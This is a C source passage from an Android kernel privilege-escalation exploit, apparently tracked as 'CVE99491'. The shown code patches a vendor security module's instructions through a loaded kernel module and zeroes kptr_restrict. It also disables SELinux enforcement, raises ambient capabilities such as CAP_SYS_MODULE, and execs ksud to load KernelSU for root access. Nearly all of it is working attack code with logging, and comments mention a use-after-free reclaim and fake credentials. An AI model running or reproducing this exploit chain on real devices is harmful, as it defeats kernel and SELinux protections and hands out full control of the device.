    for (ssize_t i = 0; i < r && b[i] && b[i] != '\n' && w + 1 < cap; i++) {
        if (b[i] != '-')
            out[w++] = b[i];
    }
    out[w] = 0;
}

static int ksu_wait_flag(const char *path, int ms)
{
    int rounds = (ms + 19) / 20;

    if (rounds < 1)
        rounds = 1;
    for (int i = 0; i < rounds; i++) {
        char b[4] = {0};
        int f = open(path, O_RDONLY);

        if (f >= 0) {
            int n = (int)read(f, b, sizeof b - 1);

            close(f);
            if (n > 0 && b[0] == '1')
                return 0;
        }
        usleep(20000);
    }
    return -1;
}

/* Parse a marker written earlier in this boot.  Returns 1 on a match and
 * fills base/patched when requested. */
static int ksu_gate_marker(unsigned long long *base, int *patched)
{
    static const char *const paths[] = {
        KSU_GATE_MARKER, KSU_GATE_MARKER_TMP,
    };
    char want[64], b[256];
    size_t wl;

    ksu_boot_id(want, sizeof want);
    if (!want[0])
        return 0;
    wl = strlen(want);
    for (size_t i = 0; i < sizeof paths / sizeof paths[0]; i++) {
        ssize_t n;
        char *p;
        int f = open(paths[i], O_RDONLY);

        if (f < 0)
            continue;
        n = read(f, b, sizeof b - 1);
        close(f);
        if (n <= 0)
            continue;
        b[n] = 0;
        p = strstr(b, "boot=");
        if (!p || strncmp(p + 5, want, wl) != 0 ||
            (p[5 + wl] && p[5 + wl] != '\n' && p[5 + wl] != '\r'))
            continue;
        if (base) {
            char *bp = strstr(b, "base=");

            *base = bp ? strtoull(bp + 5, NULL, 0) : 0;
        }
        if (patched)
            *patched = strstr(b, "patched=1") != NULL;
        return 1;
    }
    return 0;
}

static void ksu_gate_marker_write(unsigned long long base)
{
    static const char *const paths[] = {
        KSU_GATE_MARKER, KSU_GATE_MARKER_TMP,
    };
    char bid[64], b[256];
    int n;

    ksu_boot_id(bid, sizeof bid);
    if (!bid[0])
        return;
    n = snprintf(b, sizeof b, "boot=%s\nbase=0x%llx\npatched=1\n", bid,
                 base);
    for (size_t i = 0; i < sizeof paths / sizeof paths[0]; i++) {
        int f = open(paths[i], O_WRONLY | O_CREAT | O_TRUNC, 0666);

        if (f >= 0) {
            (void)!write(f, b, (size_t)n);
            close(f);
            printf("[hd] marker written: %s\n", paths[i]);
            ksu_sync();
            return;
        }
    }
}

/* finit_module can wedge before the module's init runs (observed on the OS7
 * build), which would otherwise stall the whole exploit until the vendor
 * watchdog reboots the phone.  Run the load in a child and abandon it after
 * a bounded wait so the caller can continue to the ksud handoff.
 * Returns the child's status, or 124 when the wait timed out. */
#define KSU_HD_TIMEOUT_S 12

static int ksu_load_ko_timed(const char *path, const char *params,
                             unsigned long long slide)
{
    int st = 0;
    pid_t pid;

    ksu_sync();
    pid = fork();
    if (pid < 0) {
        printf("[hd] fork failed errno=%d (%s)\n", errno, strerror(errno));
        ksu_sync();
        return -1;
    }
    if (pid == 0) {
        int rc = ksu_load_ko_direct(path, params, slide);

        ksu_sync();
        _exit(rc == 0 ? 0 : 1);
    }
    for (int i = 0; i < KSU_HD_TIMEOUT_S * 50; i++) {
        pid_t r = waitpid(pid, &st, WNOHANG);

        if (r == pid)
            return WIFEXITED(st) ? WEXITSTATUS(st) : 1;
        if (r < 0 && errno != EINTR)
            return -1;
        usleep(20000);
    }
    printf("[hd] load did not return in %ds, abandoning hdpatch\n",
           KSU_HD_TIMEOUT_S);
    ksu_sync();
    (void)kill(pid, SIGKILL);
    return 124;
}

static int ksu_deploy_hdpatch(unsigned long long slide)
{
    static const char *const off_name[KSU_HD_MAX] = {
        "patch_off", "patch_off2", "patch_off3",
    };
    static const char *const e0_name[KSU_HD_MAX] = {
        "expect0", "expect20", "expect30",
    };
    static const char *const e1_name[KSU_HD_MAX] = {
        "expect1", "expect21", "expect31",
    };
    const char *ko = getenv("CVE99491_HDPATCH");
    struct cve_hd_site sites[KSU_HD_MAX];
    unsigned long long base, mbase = 0;
    char params[320];
    int n, used = 0, ok, mpatched = 0;

    /* Returns 1 when the restore stores are (or just became) patched, so the
     * caller knows it must run the post-hd kptr handshake.  0 = stage off,
     * -1 = attempted but failed. */
    if (ksu_gate_marker(&mbase, &mpatched) && mpatched) {
        printf("[hd] already patched this boot (marker)\n");
        ksu_sync();
        return 1;
    }

    if (!ko || !*ko) {
        printf("[hd] hdpatch not staged, stage off\n");
        return 0;
    }
    n = cve_cfg_hd_sites(sites, KSU_HD_MAX);
    if (n <= 0) {
        printf("[hd] no restore-store offsets in profile, stage off\n");
        return 0;
    }
    printf("[hd] restore stores in profile: %d\n", n);
    ksu_sync();
    if (access(ko, R_OK) != 0) {
        printf("[hd] %s unreadable, skip\n", ko);
        ksu_sync();
        return 0;
    }
    /* Fallback for a failed marker write: the module cannot be loaded twice
     * in one boot, so treat its presence as "already patched". */
    if (ksu_module_present("hdpatch")) {
        printf("[hd] hdpatch already loaded, skip\n");
        ksu_sync();
        return 1;
    }
    base = g_hd_base[0] ? strtoull(g_hd_base, NULL, 0) : 0;
    if (base) {
        used = snprintf(params, sizeof params, "mod_base=%s", g_hd_base);
        printf("[hd] mod_base=%s\n", g_hd_base);
    } else {
        unsigned long long core_off = cve_cfg_module_core_base_off();

        if (!core_off) {
            printf("[hd] no mod_base and no module_core_base_off, skip\n");
            ksu_sync();
            return 0;
        }
        /* The module is hidden from /proc/modules but is still on the kernel
         * module list, which find_module() walks.  Let hdpatch resolve its
         * own core_layout.base instead of paying for the anchor scan. */
        used = snprintf(params, sizeof params,
                        "mod_name=hooks_defend mod_core_base_off=%llu",
                        core_off);
        printf("[hd] self-locate hooks_defend (core_base_off=%llu)\n",
               core_off);
    }
    /* hdpatch defaults to `str wzr,[x8]`.  Derive the zero-store from the
     * expected store instead (keep opcode/Rn/imm12, force Rt=wzr), so a
     * profile whose restore store uses another register still patches:
     * str w0,[x19] -> str wzr,[x19]. */
    for (int i = 0; i < n; i++) {
        unsigned long long want0 = sites[i].expect0;

        if (!sites[i].off || (want0 & 0xffc00000ULL) != 0xb9000000ULL)
            continue;
        {
            unsigned long long insn0 = (want0 & ~0x1fULL) | 0x1fULL;

            if ((unsigned)insn0 != 0xb900011fU) {
                used += snprintf(params + used, sizeof params - used,
                                 " insn0=0x%llx", insn0);
                if (used >= (int)sizeof params)
                    used = (int)sizeof params - 1;
                printf("[hd] zero-store insn0=0x%llx\n", insn0);
            }
        }
        break;
    }
    ksu_sync();
    /* Hand the module the runtime kptr address so it can zero the sysctl
     * itself instead of relying on a second userspace UAF store (which is
     * what froze the device on the previous run). */
    if (cve_cfg_kptr_restrict()) {
        used += snprintf(params + used, sizeof params - used,
                         " kptr_addr=0x%llx",
                         (unsigned long long)(cve_cfg_kptr_restrict() + slide));
        if (used >= (int)sizeof params)
            used = (int)sizeof params - 1;
    }
    for (int i = 0; i < n; i++) {
        unsigned long long text = 0;
        unsigned long long want0 = sites[i].expect0;
        unsigned long long want1 = sites[i].expect1;

        if (!sites[i].off)
            continue;
        /* Fingerprint each site up front only when userspace already knows
         * the base.  In self-locate mode hdpatch checks the fingerprints
         * itself and refuses to write a site that does not match. */
        if (base) {
            if (cve_kread_u64(base + sites[i].off, &text) != 0) {
                printf("[!] hd: precheck site%d read failed, skip stage\n",
                       i + 1);
                ksu_sync();
                return 0;
            }
            printf("[hd] precheck site%d +%#llx = %08x %08x\n", i + 1,
                   sites[i].off, (unsigned)(text & 0xffffffffu),
                   (unsigned)(text >> 32));
            ksu_sync();
            if ((unsigned)(text & 0xffffffffu) == 0xd2800000u &&
                (unsigned)(text >> 32) == 0xd65f03c0u)
                continue; /* already patched */
            if ((want0 || want1) &&
                ((unsigned)(text & 0xffffffffu) != (unsigned)want0 ||
                 (unsigned)(text >> 32) != (unsigned)want1)) {
                printf("[-] hd: site%d mismatch, skip stage\n", i + 1);
                ksu_sync();
                return 0;
            }
        }
        used += snprintf(params + used, sizeof params - used,
                         " %s=%llu %s=0x%llx %s=0x%llx", off_name[i],
                         sites[i].off, e0_name[i], want0, e1_name[i], want1);
        if (used >= (int)sizeof params)
            used = (int)sizeof params - 1;
    }
    (void)unlink(KSU_HD_RESULT);
    printf("[hd] finit_module %s %s\n", ko, params);
    ksu_sync();
    {
        int rc = ksu_load_ko_timed(ko, params, slide);

        printf("[hd] load returned rc=%d\n", rc);
        ksu_sync();
        if (rc != 0) {
            printf("[-] hd: hdpatch load failed (rc=%d)\n", rc);
            ksu_sync();
            return -1;
        }
    }
    {
        char b[64] = {0};
        int f;

        printf("[hd] opening verdict %s\n", KSU_HD_RESULT);
        ksu_sync();
        f = open(KSU_HD_RESULT, O_RDONLY);
        if (f < 0) {
            printf("[-] hd: no verdict file\n");
            ksu_sync();
            return -1;
        }
        {
            int nr = (int)read(f, b, sizeof b - 1);

            printf("[hd] verdict read n=%d\n", nr);
            ksu_sync();
        }
        close(f);
        ok = b[0] == '1';
        printf("[hd] verdict=%s", b);
        printf("[hd] kptr after patch=%d\n",
               read_int_file("/proc/sys/kernel/kptr_restrict"));
        ksu_sync();
    }
    if (!ok) {
        printf("[-] hd: no site patched\n");
        ksu_sync();
        return -1;
    }
    printf("[+] hd: hooks_defend restore stores patched (str wzr,[x8])\n");
    ksu_sync();
    printf("[hd] marker write start\n");
    ksu_sync();
    ksu_gate_marker_write(base);
    printf("[hd] marker write done\n");
    ksu_sync();
    return 1;
}

/* Hand the module load to the manager's ksud the verified way:
 *
 *   fake-cred task: kptr_restrict=0, checkreqprot=0, setenforce(0)
 *   fork -> worker: setenforce(0), attr/exec=u:r:shell:s0,
 *                   execve(ksud, ["ksud","late-load","--kmi",
 *                   "android13-5.15","--allow-shell"])
 *
 * ksud extracts the KMI module embedded in its own binary and resolves its
 * undefined symbols from /proc/kallsyms.  The profile's single `syms` table
 * serves vrpatch/hdpatch and the embedded-ko relink fallback; if ksud's
 * kallsyms pass fails, the payload relinks ksu-embedded.ko itself.
 *
 * A setres[ug]id(0,0,0) pair is deliberately omitted: this task's cred is
 * already genuine and cred == real_cred, so the call would be a no-op;
 * the injected mask has no CAP_SETUID, so it would just return EPERM;
 * and a real credential change would clear the ambient set -- which is
 * exactly what carries CAP_SYSLOG and CAP_SYS_MODULE into ksud.
 *
 * The enforcing watchdog armed by the caller flips Enforcing back once
 * /proc/modules shows kernelsu. */
int ksu_ksud_late_load(unsigned long long slide, const char *ksud_path,
                       int parent_handshake)
{    /* KMI comes only from the page selection; no profile derivation. */
    const char *kmi_arg = ksu_kmi();
    char *const av[] = {
        (char *)ksud_path, (char *)"late-load",
        (char *)"--kmi", (char *)kmi_arg,
        (char *)"--allow-shell", NULL
    };

    if (!kmi_arg) {
        printf("[ksu] CVE99491_KMI missing: select KMI on the page\n");
        ksu_sync();
        return -1;
    }

    char *const env[] = {
        (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
        (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
        (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
        (char *)"RUST_BACKTRACE=1", (char *)"RUST_LOG=trace", NULL
    };
    pid_t w;

    printf("[ksu] late-load slide=%#llx kmi=%s path=%s uid=%u euid=%u gid=%u\n",
           slide, kmi_arg, ksud_path,
           (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid());
    ksu_sync();

    /* Global knobs first, as the fake-cred task (ksud reads kallsyms to
     * patch the module, and selinuxfs wants checkreqprot cleared). */
    {
        int kb = read_int_file("/proc/sys/kernel/kptr_restrict");
        char eb[8] = {0};
        struct stat st;
        int eg = open("/sys/fs/selinux/enforce", O_RDONLY);
        int ew, ewe, kp, kpe;
        int f1, e1, f2;
        ssize_t n1 = -1;
        int e2 = 0;
        FILE *ps;

        if (eg >= 0) {
            (void)!read(eg, eb, 7);
            close(eg);
        }
        ew = open("/sys/fs/selinux/enforce", O_WRONLY);
        ewe = errno;
        if (ew >= 0)
            close(ew);
        kp = open("/proc/kallsyms", O_RDONLY);
        kpe = errno;
        if (kp >= 0)
            close(kp);
        printf("[ksu] enforce=%s ef_wr=%d/%d kallsyms=%d/%d\n",
               eb, ew, ewe, kp, kpe);
        if (stat("/proc/sys/kernel/kptr_restrict", &st) == 0)
            printf("[ksu] kptr stat uid=%u gid=%u mode=%o\n",
                   (unsigned)st.st_uid, (unsigned)st.st_gid,
                   (unsigned)(st.st_mode & 07777));
        else
            printf("[ksu] kptr stat errno=%d\n", errno);
        ksu_sync();

        f1 = open("/proc/sys/kernel/kptr_restrict", O_WRONLY);
        e1 = errno;
        f2 = -1;
        if (f1 >= 0) {
            n1 = write(f1, "0\n", 2);
            e2 = errno;
            close(f1);
        } else {
            f2 = open("/proc/sys/kernel/kptr_restrict", O_RDWR);
            e2 = errno;
            if (f2 >= 0) {
                n1 = write(f2, "0\n", 2);
                e2 = errno;
                close(f2);
            }
        }
        printf("[ksu] kptr before=%d os=%d o_errno=%d wr=%ld w_errno=%d rdwr_fd=%d\n",
               kb, f1, e1, (long)n1, e2, f2);
        ksu_sync();
        printf("[ksu] kptr_restrict write=%d after=%d\n",
               (int)(n1 == 2 ? 0 : -1),
               read_int_file("/proc/sys/kernel/kptr_restrict"));
        ksu_sync();
        /* Pre-exec credential snapshot: tells whether execve() is what
         * resets fsuid (the sysctl is root-owned 0644, so only fsuid 0 can
         * write it without CAP_DAC_OVERRIDE). */
        ps = fopen("/proc/self/status", "r");
        if (ps) {
            int out = open("/data/local/tmp/pstore/cve99491.prestatus",
                           O_WRONLY | O_CREAT | O_TRUNC, 0666);

            if (out >= 0) {
                char b[2048];
                size_t n;

                while ((n = fread(b, 1, sizeof b, ps)) > 0) {
                    if (write(out, b, n) != (ssize_t)n)
                        break;
                }
                close(out);
            }
            fclose(ps);
        }
    }
    (void)write_text_file("/sys/fs/selinux/checkreqprot", "0");
    (void)write_text_file("/sys/fs/selinux/enforce", "0");

    /* Neutralise the module-load guard before ksud loads kernelsu.ko.  A
     * failure stops the handoff: loading kernelsu with a live guard is
     * exactly the reboot this stage exists to avoid. */
    if (cve_cfg_gate_present()) {
        int ge = cve_gate_probe();

        printf("[ksu] gate probe before vrpatch: init_module errno=%d (8 = open)\n",
               ge);
        ksu_sync();
        if (ge != 8) {
            printf("[-] ksu: vendor module gate still closed (errno=%d), aborting\n",
                   ge);
            ksu_sync();
            return -1;
        }
    }
    if (ksu_deploy_vrpatch(slide) != 0) {
        printf("[-] vr: patch failed, aborting the load\n");
        ksu_sync();
        return -1;
    }
    /* Optional hardening: stop hooks_defend from restoring kptr_restrict.
     * Never fatal - the load path no longer depends on kptr being 0.
     *
     * The final zero must not run here: this task's UAF reclaim window is
     * gone after the gate step (see the OS7 notes), and the old local
     * cve_kptr_rezero() stalled the whole stage.  Instead report the patch
     * and park while the parent - whose SYN store is the reliable one -
     * lands the zero and releases us through hd.ok. */
    int hd = ksu_deploy_hdpatch(slide);

    if (hd > 0) {
        printf("CVE_HD_DONE\n");
        ksu_sync();
        if (!parent_handshake) {
            /* Handover owns the stage: the caller already re-zeroed kptr with
             * its own SYN store, so there is no parent flag to wait for. */
            printf("[hd] kptr re-zero: in-process, v=%d\n",
                   read_int_file("/proc/sys/kernel/kptr_restrict"));
        } else if (ksu_wait_flag("/data/local/tmp/hd.ok", 20000) != 0) {
            printf("[hd] kptr re-zero: parent timeout, v=%d\n",
                   read_int_file("/proc/sys/kernel/kptr_restrict"));
        } else {
            printf("[hd] kptr re-zero: parent done, v=%d\n",
                   read_int_file("/proc/sys/kernel/kptr_restrict"));
        }
        ksu_sync();
    } else if (hd < 0) {
        printf("[!] hd: patch failed, kptr may return to 2\n");
        ksu_sync();
    }

    /* 5.15 flow: the official ksud late-load always runs first.  The
     * manager's embedded ko is only a fallback once ksud has failed. */
    int tried_embedded = 0;

    w = fork();
    if (w < 0) {
        printf("[-] ksu: fork errno=%d\n", errno);
        ksu_sync();
        return -1;
    }
    if (w == 0) {
        /* Re-raise the ambient set for the bits the injected mask holds.
         * A plain execve() gives the new image pP' = pA' (no file caps,
         * no setuid), so the ambient set is the only thing that carries
         * CAP_SYSLOG/CAP_SYS_MODULE into ksud.  Raising requires the bits
         * to be in both permitted and inheritable, which they are. */
        static const int amb[] = { 0, 2, 16, 18, 33, 34, 35 };
        unsigned i;

        printf("[ksu] worker no_new_privs=%d\n",
               (int)prctl(PR_GET_NO_NEW_PRIVS, 0, 0, 0, 0));
        ksu_sync();
        for (i = 0; i < sizeof(amb) / sizeof(amb[0]); i++)
            (void)prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, amb[i], 0, 0);
        printf("[ksu] worker enforce after write=%d\n",
               read_int_file("/sys/fs/selinux/enforce"));
        ksu_sync();
        {
            int ef = open("/proc/self/attr/exec", O_WRONLY);

            if (ef >= 0) {
                (void)!write(ef, "u:r:shell:s0", 12);
                close(ef);
            }
        }
        printf("[ksu] worker exec %s uid=%u euid=%u\n", ksud_path,
               (unsigned)getuid(), (unsigned)geteuid());
        ksu_sync();
        /* Evidence: dump the post-exec capability state from an image that
         * inherits exactly the same ambient/attr state as ksud.  The dump
         * goes to the 0777 pstore scratch dir: this task runs with fsuid 0,
         * which is "other" for the 0771 /data/local/tmp. */
        {
            pid_t g = fork();

            if (g == 0) {
                char *const sav[] = {
                    (char *)"/system/bin/sh", (char *)"-c",
                    (char *)"{ cat /proc/self/status; echo ENF=$(cat /sys/fs/selinux/enforce); echo KPTR=$(cat /proc/sys/kernel/kptr_restrict); echo KALL=$(head -n 2 /proc/kallsyms | tr '\\n' ' '); } > /data/local/tmp/pstore/cve99491.caps 2>&1",
                    NULL
                };

                execve("/system/bin/sh", sav, env);
                _exit(1);
            }
        }
        execve(ksud_path, av, env);
        printf("[-] ksu: execve %s errno=%d\n", ksud_path, errno);
        ksu_sync();
        _exit(127);
    }
    printf("[ksu] worker pid=%d\n", (int)w);
    ksu_sync();
    /* Keep the permissive window open until the loader really finishes.
     * Callers restore Enforcing as soon as this function returns, but the
     * exec'd ksud CLI forks the actual late-load worker and exits at once:
     * waiting on the exec'd pid alone closes the window while the forked
     * loader is still reading /proc/kallsyms (EACCES).  So reap the child,
     * then keep the window open until no "ksud-late" process remains. */
    {
        int st = 0, reaped = 0, quiet = 0;

        for (int i = 0; i < 750; i++) {
            if (!reaped && waitpid(w, &st, WNOHANG) == w)
                reaped = 1;
            if (reaped && !ksu_loader_alive()) {
                /* Two extra polls cover a fork that lands just after the
                 * CLI exits, before its comm becomes visible. */
                if (++quiet >= 3)
                    break;
            } else {
                quiet = 0;
            }
            usleep(20000);
        }
        printf("[ksu] loader done: reaped=%d status=%#x alive=%d\n",
               reaped, st, ksu_loader_alive());
        ksu_sync();
        if (!reaped) {
            printf("[-] ksu: worker timeout\n");
            ksu_sync();
            return -1;
        }
        {
            const char *ko_name = getenv("KO_NAME");
            int module_ok;

            if (!ko_name || !*ko_name)
                ko_name = "kernelsu";
            module_ok = ksu_module_present(ko_name);
            printf("[ksu] module %s present=%d\n", ko_name, module_ok);
            ksu_sync();
            if (module_ok)
                return 0;
            ksu_dump_kmsg("ksud late-load failed");
            /* Second half of the fallback: ksud was tried and failed, so
             * relink the manager's own module from this task, which needs
             * no /proc/kallsyms. */
            if (!tried_embedded && access(KSU_EMBEDDED_KO, R_OK) == 0) {
                printf("[!] ksud path failed (status=%#x); relink embedded "
                       "ko\n", st);
                ksu_sync();
                if (ksu_load_relink(slide, KSU_EMBEDDED_KO) == 0) {
                    printf("[+] fallback: kernelsu loaded (embedded ko)\n");
                    ksu_sync();
                    return 0;
                }
                printf("[-] fallback: embedded ko relink failed\n");
                ksu_sync();
            }
            return -1;
        }
    }
}
